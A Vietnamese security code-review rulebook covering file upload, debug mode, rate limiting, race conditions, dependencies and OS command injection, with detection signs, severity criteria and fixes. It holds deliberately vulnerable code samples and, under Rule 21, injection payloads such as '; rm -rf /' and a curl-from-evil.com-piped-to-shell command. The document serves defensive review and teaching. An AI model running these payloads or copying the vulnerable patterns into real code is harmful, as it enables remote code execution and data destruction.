# Rule 16–21 + OTHER-CWE — upload, debug, rate limit, race, dependency, command injection

> Chi tiết đầy đủ của các rule dưới đây; `rule-kinh-dien.md` giữ bản rút gọn quyết định được của mọi rule. Đọc file này khi cần dấu hiệu nhận biết đầy đủ theo ngôn ngữ, ví dụ mẫu lỗi/dạng an toàn, và các trường hợp biên của các rule dưới đây. Kỷ luật chung, thuật ngữ L1–L4 và mức nghiêm trọng nằm ở `rule-kinh-dien.md`.

## Rule 16 — UNRESTRICTED-FILE-UPLOAD — Tải tệp lên không kiểm soát

- **Ý định:** Endpoint nhận file mà không kiểm loại/nội dung/nơi lưu — kẻ tấn công tải `shell.php` vào thư mục web rồi mở URL của nó để chạy mã trên server (RCE), hoặc tải SVG/HTML chứa script gây XSS cho người xem sau, hoặc file khổng lồ làm đầy ổ đĩa.
- **Mức nghiêm trọng mặc định:** CRITICAL khi: không kiểm phần mở rộng lẫn loại nội dung; file lưu trong thư mục được serve trực tiếp (webroot: `/public`, `/static`, `/uploads`) và server thực thi được mã ở đó (PHP/JSP…); giữ nguyên tên file từ client (kéo theo path traversal); không giới hạn kích thước. Hạ HIGH khi có kiểm phần mở rộng nhưng chỉ dựa trên tên file client gửi (dễ giả), hoặc file lưu trong thư mục tĩnh nhưng server không thực thi mã (vẫn còn XSS qua SVG/HTML).
- **Dấu hiệu nhận biết:**
  - Handler upload (multer/formidable, `request.FILES`, `$_FILES` + `move_uploaded_file`) mà không thấy: whitelist phần mở rộng, kiểm magic bytes (chữ ký đầu file — vài byte đầu xác định định dạng thật, không giả được bằng đổi tên), đổi tên ngẫu nhiên, giới hạn size.
  - Flask: không dùng `secure_filename`; Django: `FileField` không validator.
- **Kiểm chứng đường khai thác:**
  1. Đọc handler trọn: kiểm đủ bốn lớp — phần mở rộng (whitelist, không phải blacklist), loại nội dung (đừng tin header client gửi; kiểm magic bytes), tên file (client giữ hay server sinh), nơi lưu (trong/ngoài webroot, có được serve lại công khai không).
  2. Xác định ngữ cảnh thực thi của server tại thư mục lưu: PHP/Apache thực thi mọi `.php`; Node serve tĩnh thì không thực thi nhưng SVG vẫn chứa script được.
- **Ví dụ mẫu lỗi (PHP):**

```php
$target = "uploads/" . basename($_FILES["file"]["name"]);
move_uploaded_file($_FILES["file"]["tmp_name"], $target); // tải shell.php lên là chạy được
```

- **Xử lý gợi ý:** whitelist phần mở rộng + kiểm magic bytes; đổi tên file thành UUID, lưu metadata tên gốc riêng; lưu ngoài webroot và serve qua controller có kiểm quyền hoặc URL ký; giới hạn kích thước ở middleware; cân nhắc quét virus nếu file cho công chúng tải; tắt thực thi mã trong thư mục uploads ở cấu hình server.

## Rule 17 — VERBOSE-ERROR-DEBUG-MODE — Lộ chi tiết lỗi / bật debug trên môi trường thật

- **Ý định:** Chế độ debug hoặc response lỗi chi tiết để lộ đường dẫn file, câu SQL, phiên bản framework, biến môi trường, thậm chí secret — bản đồ miễn phí cho kẻ tấn công. Trường hợp tệ nhất: debugger của Flask/Werkzeug mở console chạy Python ngay trên trình duyệt (RCE).
- **Mức nghiêm trọng mặc định:** HIGH khi ở môi trường thật: Django `DEBUG=True`; Flask `app.run(debug=True)`/bật Werkzeug debugger; handler lỗi trả `err.stack`/toàn bộ đối tượng lỗi về response; Spring `server.error.include-stacktrace=always`; ASP.NET tắt customErrors; Next.js `productionBrowserSourceMaps: true` (lộ mã nguồn gốc cho mọi người). Hạ MEDIUM khi debug chỉ bật qua env với mặc định an toàn, hoặc stack trace chỉ vào log server (phải chắc log không công khai).
- **Dấu hiệu nhận biết:**
  - `DEBUG = True` ghi cứng; `app.run(... debug=True)`; `use_debugger=True`; `res.json({ error: err.stack })` và các biến thể trả `err` nguyên vẹn; config build bật source map cho bản production.
- **Kiểm chứng đường khai thác:**
  1. Đọc config theo ngữ cảnh môi trường: debug lấy từ env có mặc định tắt không, hay ghi cứng bật.
  2. Truy handler lỗi toàn cục: response thật chứa gì — thông điệp chung chung hay stack/SQL/tham số request.
  3. Kiểm source map có bị deploy công khai không.
- **Ví dụ mẫu lỗi (Django):**

```python
# settings.py chạy thật
DEBUG = True
ALLOWED_HOSTS = ['*']  # mọi lỗi đều dựng trang debug chứa cả settings + env
```

- **Xử lý gợi ý:** tắt debug trên môi trường thật, tách file env dev/prod; handler lỗi trả thông điệp chung + mã request để đối chiếu log; log chi tiết vào hệ thống log/Sentry phía server; tắt source map công khai (cần thì chỉ tải lên dịch vụ theo dõi lỗi).

## Rule 18 — MISSING-RATE-LIMIT — Thiếu giới hạn tần suất ở endpoint tốn tiền/spam/vét mã

- **Ý định:** Endpoint mà mỗi lần gọi đều làm hệ thống *tốn tiền thật hoặc tấn công được người khác* nhưng không có rate limit (giới hạn tần suất gọi) — kẻ tấn công viết script gọi hàng nghìn lần: đốt hoá đơn API AI/SMS, spam nạn nhân, vét cạn mã bí mật. Rule này chỉ nhắm **4 nhóm**: (1) gọi AI/API trả phí theo request (LLM, sinh ảnh, dịch, SMS gateway); (2) gửi email/SMS/thông báo tới địa chỉ người dùng nhập (đặt lại mật khẩu, OTP, magic link, mời bạn); (3) sinh/kiểm mã bí mật không gian nhỏ (OTP, coupon, mã mời, token đặt lại); (4) tạo giao dịch tài chính (tạo đơn, rút tiền, đổi điểm).
- **Mức nghiêm trọng mặc định:** HIGH khi endpoint công khai (không cần đăng nhập hoặc đăng ký tự do) thuộc 1 trong 4 nhóm và không có limiter/cooldown (thời gian chờ bắt buộc giữa hai lần gửi)/captcha. MEDIUM khi: đã có limit nhưng quá lỏng so với chi phí (100 lần/phút cho endpoint AI vẫn đốt tiền), limit chỉ theo IP cho endpoint gửi mail/OTP (đổi proxy là qua — cần thêm theo tài khoản/email), endpoint thuộc 4 nhóm nhưng đã yêu cầu đăng nhập và thiệt hại vừa.
- **Khi nào KHÔNG tạo finding — chỉ ghi hardening note (phần quan trọng nhất của rule):**
  - Endpoint đã có finding CRITICAL/HIGH của rule khác (SQLi, SSRF, command injection…): chiếm được máy/DB rồi thì thiếu rate limit không còn ý nghĩa — ghi "thêm rate limit" vào gợi ý sửa của finding chính nếu muốn.
  - Endpoint chỉ tốn CPU/DB chứ không tốn tiền theo request và không tấn công được ai: search không LIMIT, export CSV, render PDF, resize ảnh, gọi HTTP tới host nội bộ/allowlist. Đó là bài toán hiệu năng/DoS chung.
  - Endpoint đã đăng nhập, thuộc 4 nhóm, nhưng chi phí mỗi request nhỏ (người dùng gửi 1 email cho chính mình).
  - Không xác định được endpoint có công khai hay không (chỉ thấy hàm service, không thấy route).
  - Cả repo không có endpoint nào thuộc 4 nhóm → không ghi gì cả.
  - Tự kiểm: nếu lập luận kết luận "tác động thấp", "chỉ là DoS", "nên thêm cho chắc" → đó là hardening note, không phải finding.
- **Dấu hiệu nhận biết:** handler gọi sink tốn tiền (`openai.chat`, `anthropic.messages`, gửi mail/SMS, `stripe.charges`, kiểm `otp`/`coupon`/`invite`) mà không thấy limiter/cooldown/captcha đi kèm; không thấy biến `last_sent_at`/bộ đếm lần thử trong DB/Redis.
- **Kiểm chứng đường khai thác:**
  1. Liệt kê endpoint thuộc 4 nhóm qua sink; loại trước các trường hợp "không flag" ở trên.
  2. Kiểm limiter có thật và gắn đúng khoá: theo người dùng/email mới chặn được spam đích danh; chỉ theo IP thì hạ mức đánh giá.
  3. Ước lượng thiệt hại cụ thể: 1.000 request trong 1 phút thì ai mất gì (bao nhiêu tiền, ai bị spam, mã nào bị đoán ra). Không trả lời được cụ thể → hardening note.
  4. Lưu ý: đăng nhập không thay thế rate limit cho nhóm 1–2 — người dùng đã đăng nhập vẫn đốt tiền/spam được nếu chi phí mỗi request đủ lớn.
- **Ví dụ mẫu lỗi (Express):**

```javascript
// Endpoint AI công khai, không giới hạn — script gọi vòng lặp là đốt tiền theo giây
app.post('/api/chat', async (req, res) => {
  const result = await openai.chat.completions.create({
    model: 'gpt-4', messages: req.body.messages
  });
  res.json(result);
});
```

- **Xử lý gợi ý:** rate limit theo người dùng/email (không chỉ IP); cooldown phía backend cho gửi mail/OTP (ví dụ tối thiểu 60 giây/lần, 3–5 lần/giờ); khoá mã sau 5 lần thử sai + hết hạn 5–10 phút + huỷ mã cũ khi sinh mã mới; captcha cho endpoint gửi công khai; trần ngân sách cứng theo người dùng cho API trả phí kèm cảnh báo chi tiêu đột biến. Phân biệt Rule 06: đoán mật khẩu ở cổng đăng nhập là Rule 06; rule này là chi phí/spam/vét mã ở endpoint không phải login.

## Rule 19 — RACE-CONDITION — Đua nhau giữa kiểm tra và sử dụng (TOCTOU)

- **Ý định:** Mẫu code "đọc trạng thái → kiểm điều kiện → ghi trạng thái mới" có khe hở thời gian: hai request chạy song song cùng đọc giá trị cũ, cùng qua kiểm tra, cùng ghi — kết quả là trừ tiền hai lần nhưng số dư chỉ giảm một, bán quá số hàng tồn, dùng một coupon nhiều lần, vượt trần số lượng. TOCTOU = time-of-check to time-of-use (lệch giữa lúc kiểm tra và lúc dùng kết quả kiểm tra).
- **Mức nghiêm trọng mặc định:** HIGH khi mẫu đọc–sửa–ghi không có giao dịch/khoá xuất hiện ở: ví/tiền/thanh toán/rút tiền; trừ tồn kho; đổi coupon; trừ quota/credit; trần số lượng gắn với tiền hoặc bảo mật (số ghế trả phí, số thiết bị tin cậy, số lần dùng mã — mẫu "đếm rồi chèn": `COUNT` → so trần → `INSERT` không khoá); OTP/mã dùng một lần mà *so mã xong mới ghi lượt sai* (N request song song thử N mã trong cùng một nhịp, vượt trần khoá); kiểm quyền ở một giao dịch rồi ghi/xoá vô điều kiện ở giao dịch khác (giữa hai bước đối tượng đổi vai trò thì thao tác chạy trên trạng thái cũ). MEDIUM khi: đua trên bộ đếm không tiền (like/view); có khoá nhưng khoá không phủ hết đoạn quan trọng; khoá lạc quan (optimistic locking — ghi kèm số phiên bản, ai ghi sau bị từ chối) mà không thử lại; hai thao tác khoá nhiều bảng theo *thứ tự ngược nhau* gây deadlock (kẹt lẫn nhau, người dùng nhận lỗi 500); "tạo lười" (get-or-create) gặp lỗi trùng khoá duy nhất rồi đọc lại *trong cùng giao dịch* không thấy bản ghi (mức cô lập REPEATABLE READ) dẫn tới 404/rollback oan.
- **Khi nào KHÔNG tạo finding:** đã có chốt cuối ở tầng dữ liệu và code xử lý đúng — ràng buộc UNIQUE/CHECK, `UPDATE ... WHERE <điều kiện>` rồi kiểm số dòng bị ảnh hưởng, `INSERT ... ON CONFLICT`, tăng đếm nguyên tử (`SET x = x - 1`); khoá dòng (`FOR UPDATE`, advisory lock) bao trọn đọc–kiểm–ghi (mutex trong tiến trình chỉ đủ khi app chạy đúng một instance). "Có thể đua" mà không chỉ ra được *hai request nào, chen vào ở đâu, hệ quả gì* → hardening note. Lỗi lọt ngay cả khi gọi *tuần tự* (webhook gửi lại, chuyển trạng thái không kiểm nguồn) thuộc Rule 28 (file `rule-saas-ai.md`), không phải rule này; OTP không có trần lượt thử thuộc Rule 06 — có trần nhưng song song vượt được mới là rule này.
- **Dấu hiệu nhận biết:**
  - Hàm quanh `balance|wallet|credit|stock|inventory|quota|coupon|withdraw|transfer|redeem` có mẫu: đọc giá trị → `if` → gán lại giá trị tuyệt đối rồi lưu (`user.balance -= amount; user.save()`).
  - `COUNT(...)` đứng trước `INSERT/create` trong cùng hàm mà không khoá dòng cha/không ràng buộc duy nhất.
  - Biến đếm lượt thử OTP tăng *sau* khi so mã; hàm dạng `ensure.../getOrCreate/firstOrCreate`; xử lý lỗi trùng khoá (1062/23505/IntegrityError).
- **Kiểm chứng đường khai thác:**
  1. Đọc handler: có giao dịch bao quanh không; có `SELECT ... FOR UPDATE` hoặc điều kiện nằm ngay trong câu `UPDATE` không.
  2. Kiểm tính nguyên tử: `UPDATE wallet SET balance = balance - 50 WHERE user_id=? AND balance >= 50` là an toàn; đọc ra biến rồi ghi lại là không.
  3. Với trần số lượng: sau đếm có khoá dòng cha (tổ chức/gói) hoặc UNIQUE làm chốt cuối không.
  4. Với OTP: lượt thử được ghi *trước* hay sau khi so mã; ghi + đếm + khoá có chung một giao dịch khoá dòng theo tài khoản không.
  5. Với nhiều hàm cùng khoá ≥ 2 bảng: so thứ tự khoá giữa các hàm.
- **Ví dụ mẫu lỗi (Express):**

```javascript
app.post('/api/withdraw', async (req, res) => {
  const user = await User.findById(req.user.id);
  if (user.balance >= req.body.amount) {
    user.balance -= req.body.amount;
    await user.save(); // 2 request song song cùng thấy số dư cũ → rút 2 lần, trừ 1 lần
    await Payout.create({ userId: user.id, amount: req.body.amount });
  }
});
```

- **Xử lý gợi ý:** ưu tiên UPDATE nguyên tử kèm điều kiện + kiểm số dòng ảnh hưởng; hoặc giao dịch + `SELECT ... FOR UPDATE`; khoá lạc quan kèm thử lại; ràng buộc `CHECK (balance >= 0)` làm chốt cuối; khoá dòng cha trước khi đếm–chèn; OTP giữ lượt thử *trước* khi so mã trong cùng giao dịch; mọi hàm khoá nhiều bảng theo một thứ tự cố định; tạo lười: coi lỗi trùng là "đã có", cần đọc lại thì chạy lại toàn bộ thao tác ở giao dịch mới; khoá idempotency (mã chống trùng) cho thanh toán/rút tiền; ghi log kiểm toán mọi thay đổi số dư.

## Nguyên tắc từ Rule 20 — OUTDATED-DEPENDENCY (chỉ giữ nguyên tắc, không mang nguyên rule)

Rule gốc 20 xếp tầng B trong bản lọc: bản thân nó suy đoán lỗ hổng theo *tuổi* phiên bản thư viện — mang nguyên rule sẽ sinh finding nhiễu kiểu "thư viện cũ = nguy hiểm" mà không có bằng chứng. Chỉ giữ lại đúng một nguyên tắc:

> **Không kết luận một phụ thuộc có lỗ hổng khi chưa tra cứu.** "Phiên bản cũ" không phải bằng chứng. Muốn kết luận về CVE (mã định danh lỗ hổng công khai) của một phiên bản cụ thể thì phải tra cứu thật — đường tra qua OSV.dev là tuỳ chọn tường minh, xem mục "Tra CVE thật (tuỳ chọn)" trong SKILL.md và `phuong-phap.md`. Khi chưa tra cứu: không tạo finding theo rule 20, tối đa ghi nhận xét trung tính về việc phiên bản đã lâu chưa cập nhật nếu thật sự liên quan.

## Rule 21 — COMMAND-INJECTION — Tiêm nhiễm lệnh hệ điều hành

- **Ý định:** Dữ liệu người dùng chảy vào lệnh chạy qua shell (lớp thông dịch lệnh của hệ điều hành — bash/cmd) mà không tách bạch — kẻ tấn công thêm `; rm -rf /` hoặc `$(curl evil.com/shell.sh | sh)` vào tham số là chạy mã tùy ý trên server (RCE): chiếm máy, đọc biến môi trường chứa khoá, lấn sang mạng nội bộ.
- **Mức nghiêm trọng mặc định:** CRITICAL khi input L1 đi vào: `os.system`, `os.popen`, `subprocess` với `shell=True` (Python); `child_process.exec/execSync` (Node — khác `execFile`/`spawn` dạng mảng tham số); `system/exec/shell_exec/passthru`/backtick (PHP); `exec.Command("sh", "-c", ...)` (Go); nội suy biến vào `system` (Ruby); lệnh xây bằng f-string/template ghép tên file/URL của người dùng. Hạ HIGH khi: đã escape (`shlex.quote`, `escapeshellarg`) nhưng dùng sai (escape rồi vẫn nhúng tay vào chuỗi shell), input qua whitelist ký tự chặt trước, hoặc công cụ CLI nội bộ không lộ ra internet.
- **Dấu hiệu nhận biết:**
  - Python: `os.system(`, `os.popen(`, `subprocess.(run|call|Popen|check_output)... shell=True`. Node: `.exec(`, `.execSync(`, `shelljs.exec`. PHP: `shell_exec(`, `passthru(`, backtick chứa biến. Go: `exec.Command("sh"|"bash", "-c")`. Java: `Runtime.getRuntime().exec(String)` (dạng mảng tham số thì an toàn), `ProcessBuilder("sh", "-c")`.
- **Kiểm chứng đường khai thác:**
  1. Đọc từng điểm gọi: lệnh là *một chuỗi qua shell* hay *danh sách tham số* (argv — chương trình nhận từng tham số riêng, shell không phân tích ký tự đặc biệt nên an toàn hơn hẳn).
  2. Truy nguồn từng đoạn ghép vào lệnh: từ request/file upload/DB có gốc người dùng → L1.
  3. `subprocess.run(["cmd", arg])` không `shell=True` là an toàn với arg từ người dùng; ngược lại chuỗi lệnh có biến là CRITICAL.
- **Ví dụ mẫu lỗi (Python):**

```python
fname = request.args.get('file')
os.system(f"convert /tmp/{fname} /out/{fname}.png")
# ?file=a; rm -rf /
```

- **Xử lý gợi ý:** bỏ shell, dùng dạng danh sách tham số (`subprocess.run(["convert", f, out])`, `execFile('ping', ['-c','4', host])`); buộc phải qua shell mới escape đúng chuẩn (`shlex.quote`/`escapeshellarg`) và whitelist input; tên file chỉ lấy phần tên cuối (`basename`) và kiểm `..`; ưu tiên thư viện thay vì gọi lệnh ngoài (xử lý ảnh bằng Pillow/Sharp thay vì `convert`); chạy tiến trình bằng tài khoản ít quyền; ghi log mọi lần thực thi lệnh.

## Cơ chế mở — OTHER-CWE-<n>

Khi phát hiện một lỗi **có đường khai thác cụ thể** nhưng không khớp rule nào trong bộ này (kể cả overlay ngôn ngữ và nhóm SaaS/AI ở `rule-saas-ai.md`), vẫn tạo finding với mã định danh dạng `OTHER-CWE-<n>`, trong đó `<n>` là số hiệu CWE (Common Weakness Enumeration — danh mục chuẩn quốc tế phân loại loại điểm yếu phần mềm) mô tả đúng loại lỗi nhất. Finding OTHER-CWE tính vào kết luận và mức nghiêm trọng như mọi finding khác — cơ chế này tồn tại để rà soát viên không bỏ qua lỗi lạ, đồng thời không ép lỗi lạ vào rule gần giống (ép sai rule làm sai cả hướng sửa lẫn mức nghiêm trọng). Ngược lại, nếu chưa chỉ ra được đường khai thác thì dù lạ đến đâu cũng chỉ là hardening note, không dùng OTHER-CWE để lách kỷ luật finding.
